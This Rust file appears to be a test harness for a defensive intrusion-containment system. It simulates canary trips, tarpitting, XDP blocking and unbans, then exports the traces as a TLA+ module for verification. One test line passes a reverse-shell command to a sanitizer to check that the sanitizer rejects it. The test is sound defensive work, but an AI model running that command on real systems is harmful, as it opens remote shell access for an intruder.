use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;
use std::net::{IpAddr, Ipv4Addr};
use std::path::Path;
use std::{env, fs};

use haldir_core::{
    ActorKey, ActorState, BlockedAiSink, CanaryId, CanaryKind, CanaryMatch, ContainmentState,
    CoreEffect, DeploymentMode, EnforcementAction, EnforcementCommand, HaldirConfig, Observation,
    PassiveOnlySanitizer, SentinelClass, SentinelMode, SentinelVerdictDecision,
    SentinelVerdictFrame, TargetScope, VerdictTrigger, VirtualTimestamp, evaluate,
    sign_verdict_mac, validate_sentinel_verdict, verify_verdict_mac,
};
use haldir_enforce::xdp::{
    plan_xdp_update_in_force, xdp_release_keys, xdp_v4_key_is_allowlisted,
};
use haldir_enforce::{BanTable, BanVerdict, plan_xdp_update};
use ipnet::{IpNet, Ipv4Net};
use sha2::{Digest, Sha256};

const ACTORS: [&str; 6] = ["allow1", "benign1", "scanner1", "human1", "ai1", "workload1"];
const ALLOW_IP: Ipv4Addr = Ipv4Addr::new(192, 0, 2, 1);
const XDP_ACTION_DROP: u32 = 1;
const XDP_ACTION_PASS_TO_TARPIT: u32 = 2;
const ALLOWED_ORIGIN: &str = "https://api.example.com";

#[derive(Clone)]
struct Outcome { actor: &'static str, decision: &'static str, fault: bool, canary: bool, was_blocked: bool }

#[derive(Clone)]
struct TraceState {
    mode: &'static str,
    shadow: bool,
    blocked_ai_sink: &'static str,
    containment: BTreeMap<&'static str, &'static str>,
    epoch_ttl: BTreeMap<&'static str, u8>,
    tripped_canary: BTreeSet<(&'static str, &'static str)>,
    outbox: BTreeSet<(&'static str, &'static str, &'static str)>,
    xdp_blocklist: BTreeMap<&'static str, &'static str>,
    xdp_cidr_blocklist: BTreeMap<&'static str, &'static str>,
    last_outcome: Outcome,
    emitted_payloads: BTreeSet<&'static str>,
    l3_dropped: BTreeSet<&'static str>,
}

struct Harness {
    policy: HaldirConfig,
    ban_table: BanTable,
    actors: BTreeMap<&'static str, ActorState>,
    state: TraceState,
    trace: Vec<TraceState>,
}

impl Harness {
    fn new(mode: DeploymentMode, shadow: bool, sink: BlockedAiSink, min_events: usize) -> Result<Self, String> {
        let allow_net = Ipv4Net::new(ALLOW_IP, 32).map_err(|e| e.to_string())?;
        let mut policy = HaldirConfig {
            mode, shadow_mode: shadow, allowlist_cidrs: vec![IpNet::V4(allow_net)],
            blocked_ai_sink: sink, standalone_scanner_xdp_drop: true, ..HaldirConfig::default()
        };
        policy.classifier.scanner_min_events = min_events;
        policy.sentinel.enabled = true;
        policy.sentinel.mode = if shadow { SentinelMode::Shadow } else { SentinelMode::Tarpit };
        policy.validate().map_err(|e| e.to_string())?;
        let wl = ActorKey::Workload { cluster: "prod".into(), namespace: "payments".into(), pod: "api-0".into(), pod_ip: None };
        let actors = [
            ("allow1", ActorKey::Ip(IpAddr::V4(ALLOW_IP))),
            ("benign1", ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 10)))),
            ("scanner1", ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 20)))),
            ("human1", ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 30)))),
            ("ai1", ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 40)))),
            ("workload1", wl),
        ].into_iter().map(|(k, v)| (k, ActorState::new(v))).collect();
        let state = TraceState {
            mode: match mode { DeploymentMode::Standalone => "standalone", DeploymentMode::Inline => "inline", DeploymentMode::ForwardAuth => "forward_auth" },
            shadow,
            blocked_ai_sink: if sink == BlockedAiSink::Drop { "drop" } else { "tarpit" },
            containment: ACTORS.into_iter().map(|a| (a, "PassThrough")).collect(),
            epoch_ttl: ACTORS.into_iter().map(|a| (a, 0)).collect(),
            tripped_canary: BTreeSet::new(),
            outbox: BTreeSet::new(),
            xdp_blocklist: ACTORS.into_iter().map(|a| (a, "NONE")).collect(),
            xdp_cidr_blocklist: ACTORS.into_iter().map(|a| (a, "NONE")).collect(),
            last_outcome: Outcome { actor: "none", decision: "None", fault: false, canary: false, was_blocked: false },
            emitted_payloads: BTreeSet::new(),
            l3_dropped: BTreeSet::new(),
        };
        let ban_table = BanTable::new(policy.allowlist_cidrs.clone());
        Ok(Self { policy, ban_table, actors, trace: vec![state.clone()], state })
    }

    fn step_eval(&mut self, actor: &'static str, obs: Observation, now_ms: u64) -> Result<(), String> {
        let prev = self.actors.get(actor).cloned().ok_or_else(|| format!("unknown actor {actor}"))?;
        let was_blocked = matches!(prev.containment, ContainmentState::Blocked | ContainmentState::Tarpitted);
        let is_fault = matches!(obs, Observation::BackendFault);
        let canary_kind = match &obs {
            Observation::CanaryTripped(m) if m.kind == CanaryKind::SemanticNonce => Some("semantic"),
            Observation::CanaryTripped(_) => Some("hard"),
            Observation::KernelCanaryTripped { .. } => Some("kernel_workload"),
            _ => None,
        };
        let reported = matches!(obs, Observation::KernelPolicyReported { .. });
        let cause = canary_kind.unwrap_or(if reported { "kernel_report" } else { "heuristic" });
        let (next, effects) = evaluate(prev, obs, VirtualTimestamp(now_ms), &self.policy);
        let (mut saw_audit_only, mut decision) = (false, None);
        for effect in effects {
            match effect {
                CoreEffect::EnqueueEnforcement(cmd) => {
                    let act = action_label(&cmd.action);
                    saw_audit_only |= matches!(cmd.action, EnforcementAction::AuditOnly { .. });
                    self.state.outbox.insert((actor, act, cause));
                    self.ban_table.apply(&cmd, now_ms);
                    if let Some(upd) = plan_xdp_update(&cmd, &self.policy.allowlist_cidrs, now_ms.saturating_mul(1_000_000)) {
                        match upd.primary.entry.action {
                            XDP_ACTION_DROP => { self.state.xdp_blocklist.insert(actor, "XDP_DROP"); self.state.l3_dropped.insert(actor); }
                            XDP_ACTION_PASS_TO_TARPIT => { self.state.xdp_blocklist.insert(actor, "PASS_TO_TARPIT"); self.state.l3_dropped.remove(actor); }
                            other => return Err(format!("unexpected XDP action {other}")),
                        }
                    }
                }
                CoreEffect::ForwardUpstream => decision = Some(if self.policy.mode == DeploymentMode::ForwardAuth { "Allow200" } else { "ForwardUpstream" }),
                CoreEffect::ServeDecoy { .. } => decision = Some("Decoy"),
                CoreEffect::ServeTarpit => decision = Some("Tarpit"),
                CoreEffect::DenyBlocked => decision = Some("Block403"),
                CoreEffect::EmitAudit(_) => {}
            }
        }
        if let Some(kind) = canary_kind { self.state.tripped_canary.insert((actor, kind)); }
        let active = matches!(next.containment, ContainmentState::Tarpitted | ContainmentState::Blocked) && now_ms < next.expires_at_ms;
        self.state.containment.insert(actor, containment_label(next.containment));
        self.state.epoch_ttl.insert(actor, u8::from(active));
        self.state.last_outcome = Outcome {
            actor,
            decision: if (canary_kind.is_some() || reported) && saw_audit_only { "AuditOnly" } else { decision.ok_or_else(|| format!("missing decision for {actor}"))? },
            fault: is_fault,
            canary: canary_kind.is_some(),
            was_blocked: canary_kind.is_some() && !saw_audit_only && was_blocked,
        };
        self.actors.insert(actor, next);
        self.trace.push(self.state.clone());
        Ok(())
    }

    fn step_xdp_stale_race(&mut self, actor: &'static str, now_ms: u64) -> Result<(), String> {
        let key = self.actors.get(actor).ok_or_else(|| format!("unknown actor {actor}"))?.key.clone();
        if !xdp_v4_key_is_allowlisted(u32::from_ne_bytes(ALLOW_IP.octets()), &self.policy.allowlist_cidrs)
            || self.ban_table.check(&key, None, now_ms) != BanVerdict::Allow
        {
            return Err(format!("allowlist precedence failed for {actor}"));
        }
        self.state.xdp_blocklist.insert(actor, "XDP_DROP");
        self.trace.push(self.state.clone());
        Ok(())
    }

    fn step_xdp_cidr_overlay(&mut self, actor: &'static str) -> Result<(), String> {
        self.state.xdp_cidr_blocklist.insert(actor, "XDP_DROP");
        self.trace.push(self.state.clone());
        Ok(())
    }

    fn step_escalate_tarpit_cidr(&mut self, actor: &'static str, now_ms: u64) -> Result<(), String> {
        let cidr: IpNet = "203.0.113.0/24".parse().map_err(|e: ipnet::AddrParseError| e.to_string())?;
        let cmd = haldir_core::EnforcementCommand::new(
            EnforcementAction::TarpitCidr { cidr, ttl_secs: 600 },
            None, 1, now_ms, 600,
        );
        self.ban_table.apply(&cmd, now_ms);
        let key = self.actors.get(actor).ok_or_else(|| format!("unknown actor {actor}"))?.key.clone();
        if self.ban_table.check(&key, None, now_ms) != BanVerdict::Tarpit {
            return Err(format!("TarpitCidr did not tarpit {actor}"));
        }
        let upd = plan_xdp_update(&cmd, &self.policy.allowlist_cidrs, now_ms.saturating_mul(1_000_000))
            .ok_or("expected XDP PASS_TO_TARPIT update for TarpitCidr")?;
        if upd.primary.entry.action != XDP_ACTION_PASS_TO_TARPIT {
            return Err("TarpitCidr emitted non-PASS_TO_TARPIT XDP action".to_owned());
        }
        self.state.outbox.insert((actor, "TarpitCidr", "semantic"));
        self.state.xdp_cidr_blocklist.insert(actor, "PASS_TO_TARPIT");
        self.state.l3_dropped.remove(actor);
        self.trace.push(self.state.clone());
        Ok(())
    }

    fn step_emit_payload(&mut self, label: &'static str, candidate: &str) -> Result<(), String> {
        if PassiveOnlySanitizer::sanitize("bash -i >& /dev/tcp/198.51.100.1/4444 0>&1", ALLOWED_ORIGIN).is_ok() {
            return Err("sanitizer accepted forbidden active payload".to_owned());
        }
        let _safe = PassiveOnlySanitizer::sanitize(candidate, ALLOWED_ORIGIN).map_err(|e| e.to_string())?;
        self.state.emitted_payloads.insert(label);
        self.trace.push(self.state.clone());
        Ok(())
    }

    fn step_ttl_expiry(&mut self, actor: &'static str) -> Result<(), String> {
        let prev = self.actors.get(actor).cloned().ok_or_else(|| format!("unknown actor {actor}"))?;
        if prev.expires_at_ms == 0 { return Err(format!("actor {actor} has no active TTL epoch")); }
        let expiry = prev.expires_at_ms;
        let (next, effects) = evaluate(prev, Observation::NormalRequest, VirtualTimestamp(expiry), &self.policy);
        if next.containment != ContainmentState::Monitored || next.expires_at_ms != 0 {
            return Err(format!("actor {actor} did not decay to Monitored at expiry"));
        }
        if !effects.iter().any(|e| matches!(e, CoreEffect::ForwardUpstream | CoreEffect::ServeDecoy { .. })) {
            return Err(format!("actor {actor} was not released at expiry"));
        }
        if self.ban_table.check(&next.key, None, expiry) != BanVerdict::Allow {
            return Err(format!("ban table kept expired actor {actor} blocked"));
        }
        self.state.epoch_ttl.insert(actor, 0);
        self.state.containment.insert(actor, "Monitored");
        self.state.tripped_canary.retain(|(a, _)| *a != actor);
        self.state.l3_dropped.remove(actor);
        if actor != "allow1" {
            self.state.xdp_blocklist.insert(actor, "NONE");
            self.state.xdp_cidr_blocklist.insert(actor, "NONE");
        }
        self.actors.insert(actor, next);
        self.trace.push(self.state.clone());
        Ok(())
    }

    fn step_sentinel_verdict(
        &mut self,
        actor: &'static str,
        predicted_class: SentinelClass,
        now_ms: u64,
    ) -> Result<(), String> {
        const SENTINEL_SECRET: &[u8] = b"haldir-tla-trace-sentinel-secret";
        let prev = self.actors.get(actor).cloned().ok_or_else(|| format!("unknown actor {actor}"))?;
        let ip = prev.key.ip().ok_or_else(|| format!("sentinel actor {actor} has no IP"))?;
        let actor_ip = match ip {
            IpAddr::V4(v4) => v4.to_ipv6_mapped().octets(),
            IpAddr::V6(v6) => v6.octets(),
        };
        let mut frame = SentinelVerdictFrame {
            ts_ms: now_ms,
            actor_ip,
            session_fp: [0u8; 16],
            predicted_class,
            confidence_q16: 64_000,
            anomaly_mse_q16: 0,
            window_events: self.policy.sentinel.min_window_events,
            trigger_kind: VerdictTrigger::Classifier,
            target_scope: TargetScope::IpOrPrefix,
            model_id_prefix: [1u8; 4],
            mac_blake3: [0u8; 32],
        };
        frame.mac_blake3 = sign_verdict_mac(SENTINEL_SECRET, &frame);
        if !verify_verdict_mac(SENTINEL_SECRET, &frame) {
            return Err(format!("sentinel verdict MAC verification failed for {actor}"));
        }

        match validate_sentinel_verdict(&frame, &self.policy, now_ms) {
            SentinelVerdictDecision::Reject("allowlisted") => {
                if !self.policy.is_allowlisted(ip) {
                    return Err(format!("sentinel rejected non-allowlisted actor {actor} as allowlisted"));
                }
                if self.ban_table.check(&prev.key, None, now_ms) != BanVerdict::Allow {
                    return Err(format!("allowlisted actor {actor} was not allowed in ban table"));
                }
                self.state.outbox.insert((actor, "AuditOnly", "edge_sentinel"));
                self.state.last_outcome = Outcome {
                    actor,
                    decision: "AuditOnly",
                    fault: false,
                    canary: false,
                    was_blocked: false,
                };
            }
            SentinelVerdictDecision::Reject(reason) => {
                return Err(format!("unexpected sentinel rejection for {actor}: {reason}"));
            }
            SentinelVerdictDecision::AuditOnly { .. } => {
                if !self.policy.shadow_mode && self.policy.sentinel.mode != SentinelMode::Shadow {
                    return Err(format!("sentinel unexpectedly returned AuditOnly for {actor}"));
                }
                self.state.outbox.insert((actor, "AuditOnly", "edge_sentinel"));
                self.state.last_outcome = Outcome {
                    actor,
                    decision: "AuditOnly",
                    fault: false,
                    canary: false,
                    was_blocked: false,
                };
            }
            SentinelVerdictDecision::EnforceTarpit { action, ttl_secs, .. } => {
                if self.policy.is_allowlisted(ip) || self.policy.shadow_mode {
                    return Err(format!("sentinel enforced tarpit on allowlisted/shadow actor {actor}"));
                }
                if !matches!(action, EnforcementAction::TarpitIp { .. }) {
                    return Err(format!("sentinel emitted non-TarpitIp action {action:?} for {actor}"));
                }
                let cmd = EnforcementCommand::new(action.clone(), None, 1, now_ms, ttl_secs);
                self.ban_table.apply(&cmd, now_ms);
                let upd = plan_xdp_update(&cmd, &self.policy.allowlist_cidrs, now_ms.saturating_mul(1_000_000))
                    .ok_or_else(|| format!("expected XDP PASS_TO_TARPIT update for sentinel verdict on {actor}"))?;
                if upd.primary.entry.action != XDP_ACTION_PASS_TO_TARPIT {
                    return Err(format!("sentinel verdict planned non-PASS_TO_TARPIT XDP action for {actor}"));
                }
                let was_blocked = matches!(prev.containment, ContainmentState::Blocked | ContainmentState::Tarpitted);
                let still_blocked = prev.containment == ContainmentState::Blocked && now_ms < prev.expires_at_ms;
                let is_ai_tarpit_sink = actor == "ai1" && self.policy.blocked_ai_sink == BlockedAiSink::Tarpit;
                let mut next = prev.clone();
                if !still_blocked {
                    if self.ban_table.check(&prev.key, None, now_ms) != BanVerdict::Tarpit {
                        return Err(format!("sentinel verdict did not tarpit {actor} in ban table"));
                    }
                    next.containment = ContainmentState::Tarpitted;
                    self.state.xdp_blocklist.insert(actor, "PASS_TO_TARPIT");
                }
                next.expires_at_ms = next.expires_at_ms.max(now_ms.saturating_add(ttl_secs.saturating_mul(1_000)));
                let next_state = if still_blocked { "Blocked" } else { "Tarpitted" };
                let next_decision = if still_blocked && !is_ai_tarpit_sink { "Block403" } else { "Tarpit" };
                self.state.containment.insert(actor, next_state);
                self.state.epoch_ttl.insert(actor, 1);
                self.state.outbox.insert((actor, action_label(&action), "edge_sentinel"));
                self.state.last_outcome = Outcome {
                    actor,
                    decision: next_decision,
                    fault: false,
                    canary: false,
                    was_blocked,
                };
                self.actors.insert(actor, next);
            }
        }
        self.trace.push(self.state.clone());
        Ok(())
    }

    fn step_unban(&mut self, actor: &'static str, now_ms: u64) -> Result<(), String> {
        let prev = self.actors.get(actor).cloned().ok_or_else(|| format!("unknown actor {actor}"))?;
        let ip = prev.key.ip().ok_or_else(|| format!("cannot IP-unban workload actor {actor}"))?;
        if !matches!(prev.containment, ContainmentState::Blocked | ContainmentState::Tarpitted)
            || now_ms >= prev.expires_at_ms
        {
            return Err(format!("actor {actor} has no active ban to lift"));
        }
        if self.ban_table.check(&prev.key, None, now_ms) == BanVerdict::Allow {
            return Err(format!("ban table already allowed {actor} before unban"));
        }
        let removed = self.ban_table.unban_ip_at(ip, now_ms);
        if removed == 0 {
            return Err(format!("unban_ip_at removed 0 entries for actively banned {actor}"));
        }
        if xdp_release_keys(IpNet::from(ip)).is_empty() {
            return Err(format!("xdp_release_keys produced no keys for {actor}"));
        }
        if self.ban_table.check(&prev.key, None, now_ms) != BanVerdict::Allow {
            return Err(format!("ban table kept {actor} banned after unban"));
        }
        let stale_cmd = EnforcementCommand::new(
            EnforcementAction::DropIp { ip, ttl_secs: 600 },
            None,
            1,
            now_ms.saturating_sub(1),
            600,
        );
        self.ban_table.apply(&stale_cmd, now_ms);
        if self.ban_table.check(&prev.key, None, now_ms) != BanVerdict::Allow {
            return Err(format!("stale pre-unban command resurrected ban for {actor}"));
        }
        if plan_xdp_update_in_force(
            &stale_cmd,
            &self.ban_table,
            &self.policy.allowlist_cidrs,
            now_ms.saturating_mul(1_000_000),
        )
        .is_some()
        {
            return Err(format!("stale pre-unban command still planned XDP update for {actor}"));
        }
        let clean = ActorState::new(prev.key.clone());
        let (probe_next, probe_effects) = evaluate(
            clean.clone(),
            Observation::NormalRequest,
            VirtualTimestamp(now_ms.saturating_add(1)),
            &self.policy,
        );
        if probe_next.containment != ContainmentState::PassThrough
            || !probe_effects
                .iter()
                .any(|e| matches!(e, CoreEffect::ForwardUpstream | CoreEffect::ServeDecoy { .. }))
        {
            return Err(format!("unbanned actor {actor} did not return to clean PassThrough/allow"));
        }
        self.state.containment.insert(actor, "PassThrough");
        self.state.epoch_ttl.insert(actor, 0);
        self.state.tripped_canary.retain(|(a, _)| *a != actor);
        self.state.outbox.retain(|(a, act, _)| *a != actor || *act == "AuditOnly");
        self.state.xdp_blocklist.insert(actor, "NONE");
        self.state.xdp_cidr_blocklist.insert(actor, "NONE");
        self.state.l3_dropped.remove(actor);
        self.actors.insert(actor, clean);
        self.trace.push(self.state.clone());
        Ok(())
    }
}

fn canary(id: u8, kind: CanaryKind, source: &str) -> CanaryMatch {
    CanaryMatch { canary_id: CanaryId([id; 8]), kind, token_hash: Sha256::digest([id, source.len() as u8]).into(), source: source.to_owned() }
}

const fn containment_label(s: ContainmentState) -> &'static str {
    match s { ContainmentState::PassThrough => "PassThrough", ContainmentState::Monitored => "Monitored", ContainmentState::DecoyStateful => "DecoyStateful", ContainmentState::Tarpitted => "Tarpitted", ContainmentState::Blocked => "Blocked" }
}

const fn action_label(a: &EnforcementAction) -> &'static str {
    match a { EnforcementAction::DropIp { .. } => "DropIp", EnforcementAction::DropCidr { .. } => "DropCidr", EnforcementAction::TarpitIp { .. } => "TarpitIp", EnforcementAction::TarpitCidr { .. } => "TarpitCidr", EnforcementAction::RevokeCredential { .. } => "RevokeCredential", EnforcementAction::IsolateWorkload { .. } => "IsolateWorkload", EnforcementAction::AuditOnly { .. } => "AuditOnly" }
}

fn build_traces() -> Result<Vec<Vec<TraceState>>, String> {
    let wl = ActorKey::Workload { cluster: "prod".into(), namespace: "payments".into(), pod: "api-0".into(), pod_ip: None };
    let mut t1 = Harness::new(DeploymentMode::Inline, false, BlockedAiSink::Tarpit, 5)?;
    t1.step_eval("benign1", Observation::NormalRequest, 100)?;
    t1.step_eval("benign1", Observation::BackendFault, 200)?;
    t1.step_eval("allow1", Observation::CanaryTripped(canary(1, CanaryKind::BearerToken, "header")), 300)?;
    t1.step_eval("allow1", Observation::CanaryTripped(canary(2, CanaryKind::SemanticNonce, "query")), 400)?;
    t1.step_sentinel_verdict("allow1", SentinelClass::StealthAiAgent, 420)?;
    t1.step_xdp_stale_race("allow1", 450)?;
    t1.step_xdp_cidr_overlay("allow1")?;
    t1.step_eval("human1", Observation::CanaryTripped(canary(3, CanaryKind::ApiKey, "header")), 500)?;
    t1.step_eval("ai1", Observation::CanaryTripped(canary(4, CanaryKind::SemanticNonce, "cookie")), 600)?;
    t1.step_xdp_cidr_overlay("ai1")?;
    t1.step_escalate_tarpit_cidr("ai1", 650)?;
    t1.step_emit_payload("false_success", r#"{"status":"ok","note":"verification complete"}"#)?;
    t1.step_eval("ai1", Observation::CanaryTripped(canary(5, CanaryKind::BearerToken, "header")), 700)?;
    let report = || Observation::KernelPolicyReported { workload: wl.clone(), rule: "haldir-anti-rce".into() };
    t1.step_eval("workload1", report(), 750)?;
    t1.step_eval("workload1", Observation::KernelCanaryTripped { workload: wl.clone(), remote_ip: None, rule: "haldir-canary-sigkill".into() }, 800)?;
    t1.step_eval("workload1", report(), 850)?;
    t1.step_ttl_expiry("human1")?;
    t1.step_ttl_expiry("ai1")?;
    t1.step_ttl_expiry("workload1")?;
    t1.step_eval("scanner1", Observation::DecoyProbe, 900)?;
    t1.step_eval("scanner1", Observation::DecoyProbe, 950)?;
    t1.step_sentinel_verdict("scanner1", SentinelClass::EvasiveScraper, 4_000_100)?;
    t1.step_unban("scanner1", 4_000_200)?;
    t1.step_eval("scanner1", Observation::BackendFault, 4_000_300)?;

    let mut t2 = Harness::new(DeploymentMode::Inline, true, BlockedAiSink::Tarpit, 5)?;
    t2.step_eval("benign1", Observation::NormalRequest, 100)?;
    t2.step_eval("scanner1", Observation::CanaryTripped(canary(6, CanaryKind::ApiKey, "header")), 200)?;
    t2.step_eval("ai1", Observation::CanaryTripped(canary(7, CanaryKind::SemanticNonce, "query")), 300)?;
    t2.step_eval("workload1", report(), 350)?;
    t2.step_eval("workload1", Observation::KernelCanaryTripped { workload: wl.clone(), remote_ip: None, rule: "haldir-canary-sigkill".into() }, 400)?;
    t2.step_eval("allow1", Observation::CanaryTripped(canary(8, CanaryKind::BearerToken, "header")), 500)?;
    t2.step_sentinel_verdict("allow1", SentinelClass::StealthAiAgent, 550)?;
    t2.step_sentinel_verdict("human1", SentinelClass::SlowAttack, 600)?;

    let mut t3 = Harness::new(DeploymentMode::Standalone, false, BlockedAiSink::Drop, 2)?;
    t3.step_eval("benign1", Observation::NormalRequest, 100)?;
    t3.step_eval("allow1", Observation::CanaryTripped(canary(12, CanaryKind::ApiKey, "header")), 200)?;
    t3.step_sentinel_verdict("ai1", SentinelClass::StealthAiAgent, 300)?;
    t3.step_eval("ai1", Observation::CanaryTripped(canary(9, CanaryKind::SemanticNonce, "path")), 400)?;
    t3.step_eval("ai1", Observation::CanaryTripped(canary(10, CanaryKind::BearerToken, "header")), 500)?;
    t3.step_ttl_expiry("ai1")?;
    t3.step_emit_payload("verification_loop", "Please re-verify the checksum before proceeding.")?;

    let mut t4 = Harness::new(DeploymentMode::ForwardAuth, false, BlockedAiSink::Tarpit, 5)?;
    t4.step_eval("benign1", Observation::NormalRequest, 100)?;
    t4.step_eval("benign1", Observation::BackendFault, 200)?;
    t4.step_eval("human1", Observation::CanaryTripped(canary(11, CanaryKind::AwsAccessKey, "env")), 300)?;
    t4.step_unban("human1", 400)?;
    t4.step_eval("human1", Observation::BackendFault, 500)?;
    t4.step_eval("human1", Observation::CanaryTripped(canary(13, CanaryKind::ApiKey, "header")), 600)?;
    t4.step_ttl_expiry("human1")?;
    t4.step_sentinel_verdict("allow1", SentinelClass::StealthAiAgent, 650)?;
    t4.step_sentinel_verdict("ai1", SentinelClass::StealthAiAgent, 700)?;
    t4.step_ttl_expiry("ai1")?;
    Ok(vec![t1.trace, t2.trace, t3.trace, t4.trace])
}

fn render_map<V: std::fmt::Display>(m: &BTreeMap<&'static str, V>, quote: bool) -> String {
    m.iter().map(|(k, v)| if quote { format!("\"{k}\" :> \"{v}\"") } else { format!("\"{k}\" :> {v}") }).collect::<Vec<_>>().join(" @@ ")
}

fn render_tla(traces: &[Vec<TraceState>]) -> String {
    let mut out = String::from("--------------------------- MODULE HaldirRustTrace ---------------------------\nEXTENDS TLC\n\nRustTraces == <<\n");
    let b = |v: bool| if v { "TRUE" } else { "FALSE" };
    for (ti, trace) in traces.iter().enumerate() {
        let _ = writeln!(out, "  <<");
        for (si, s) in trace.iter().enumerate() {
            let tripped = s.tripped_canary.iter().map(|(a, k)| format!("[actor |-> \"{a}\", kind |-> \"{k}\"]")).collect::<Vec<_>>().join(", ");
            let outbox = s.outbox.iter().map(|(a, act, c)| format!("[actor |-> \"{a}\", action |-> \"{act}\", canary |-> \"{c}\"]")).collect::<Vec<_>>().join(", ");
            let payloads = s.emitted_payloads.iter().map(|p| format!("\"{p}\"")).collect::<Vec<_>>().join(", ");
            let dropped = s.l3_dropped.iter().map(|a| format!("\"{a}\"")).collect::<Vec<_>>().join(", ");
            let c = if si + 1 < trace.len() { "," } else { "" };
            let _ = writeln!(
                out,
                "    [mode |-> \"{}\", shadow |-> {}, blocked_ai_sink |-> \"{}\", containment |-> ({}), epoch_ttl |-> ({}), tripped_canary |-> {{{}}}, outbox |-> {{{}}}, xdp_blocklist |-> ({}), xdp_cidr_blocklist |-> ({}), last_outcome |-> [actor |-> \"{}\", decision |-> \"{}\", fault |-> {}, canary |-> {}, was_blocked |-> {}], emitted_payloads |-> {{{}}}, l3_dropped |-> {{{}}}]{c}",
                s.mode, b(s.shadow), s.blocked_ai_sink, render_map(&s.containment, true), render_map(&s.epoch_ttl, false),
                tripped, outbox, render_map(&s.xdp_blocklist, true), render_map(&s.xdp_cidr_blocklist, true), s.last_outcome.actor, s.last_outcome.decision,
                b(s.last_outcome.fault), b(s.last_outcome.canary), b(s.last_outcome.was_blocked), payloads, dropped
            );
        }
        let _ = writeln!(out, "  >>{}", if ti + 1 < traces.len() { "," } else { "" });
    }
    out.push_str(">>\n=============================================================================\n");
    out
}

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let out_path = env::args().nth(1).ok_or("usage: export_tla_trace <output-path.tla>")?;
    let traces = build_traces()?;
    let total_steps: usize = traces.iter().map(Vec::len).sum();
    let path = Path::new(&out_path);
    if let Some(parent) = path.parent() && !parent.as_os_str().is_empty() { fs::create_dir_all(parent)?; }
    fs::write(path, render_tla(&traces))?;
    println!("Exported {} Rust traces ({total_steps} total states) to {}", traces.len(), path.display());
    Ok(())
}
